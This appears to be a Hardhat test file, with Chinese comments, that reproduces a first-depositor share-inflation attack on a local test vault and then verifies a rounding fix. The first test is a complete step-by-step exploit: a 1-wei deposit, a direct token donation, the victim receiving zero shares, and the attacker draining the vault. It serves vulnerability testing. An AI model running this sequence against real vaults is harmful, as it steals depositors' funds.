const { ethers } = require("hardhat");
const assert = require("assert");

describe("First Depositor / Share Inflation PoC（首存者份额通胀）", function () {
  it("漏洞版：捐赠膨胀份额价格，受害者 0 份额被抽干", async function () {
    const [, victim, attacker] = await ethers.getSigners();

    const Token = await ethers.getContractFactory("Token");
    const asset = await Token.deploy("Asset", "AST");
    await asset.waitForDeployment();

    await asset.mint(attacker.address, ethers.parseEther("2000"));
    await asset.mint(victim.address, ethers.parseEther("1000"));

    const ShareVault = await ethers.getContractFactory("ShareVault");
    const vault = await ShareVault.deploy(await asset.getAddress());
    await vault.waitForDeployment();

    // 1. 攻击者存 1 wei → 1 份额
    await asset.connect(attacker).approve(await vault.getAddress(), 1);
    await vault.connect(attacker).deposit(1);

    // 2. 攻击者直接"捐赠" 1000 代币（绕过 deposit）
    await asset.connect(attacker).transfer(await vault.getAddress(), ethers.parseEther("1000"));

    // 3. 受害者存 1000 代币 → 0 份额
    await asset.connect(victim).approve(await vault.getAddress(), ethers.parseEther("1000"));
    await vault.connect(victim).deposit(ethers.parseEther("1000"));
    const victimShares = await vault.shares(victim.address);
    console.log("[漏洞版] 受害者份额:", victimShares.toString(), "(应 0)");

    // 4. 攻击者 withdraw 抽干
    await vault.connect(attacker).withdraw();
    const attackerBal = await asset.balanceOf(attacker.address);
    console.log("[漏洞版] 攻击者余额:", ethers.formatEther(attackerBal), "AST (初始 2000)");

    assert.strictEqual(victimShares.toString(), "0", "受害者份额应为 0");
    assert.ok(attackerBal > ethers.parseEther("2000"), "攻击者应抽走受害者资金（>2000）");
    console.log("✓ 复现成功\n");
  });

  it("修复版：向上取整，受害者至少 1 份额不被抽干", async function () {
    const [, victim, attacker] = await ethers.getSigners();

    const Token = await ethers.getContractFactory("Token");
    const asset = await Token.deploy("Asset", "AST");
    await asset.waitForDeployment();

    await asset.mint(attacker.address, ethers.parseEther("2000"));
    await asset.mint(victim.address, ethers.parseEther("1000"));

    const ShareVaultFixed = await ethers.getContractFactory("ShareVaultFixed");
    const vault = await ShareVaultFixed.deploy(await asset.getAddress());
    await vault.waitForDeployment();

    await asset.connect(attacker).approve(await vault.getAddress(), 1);
    await vault.connect(attacker).deposit(1);
    await asset.connect(attacker).transfer(await vault.getAddress(), ethers.parseEther("1000"));

    await asset.connect(victim).approve(await vault.getAddress(), ethers.parseEther("1000"));
    await vault.connect(victim).deposit(ethers.parseEther("1000"));
    const victimShares = await vault.shares(victim.address);
    console.log("[修复版] 受害者份额:", victimShares.toString(), "(应 >= 1)");

    // 受害者能取回自己的钱（份额未被 0 化）
    await vault.connect(victim).withdraw();
    const victimBal = await asset.balanceOf(victim.address);
    console.log("[修复版] 受害者取回余额:", ethers.formatEther(victimBal), "AST");

    assert.ok(victimShares >= 1n, "受害者应至少获得 1 份额");
    assert.ok(victimBal > ethers.parseEther("900"), "受害者应取回大部分资金");
    console.log("✓ 修复验证成功\n");
  });
});
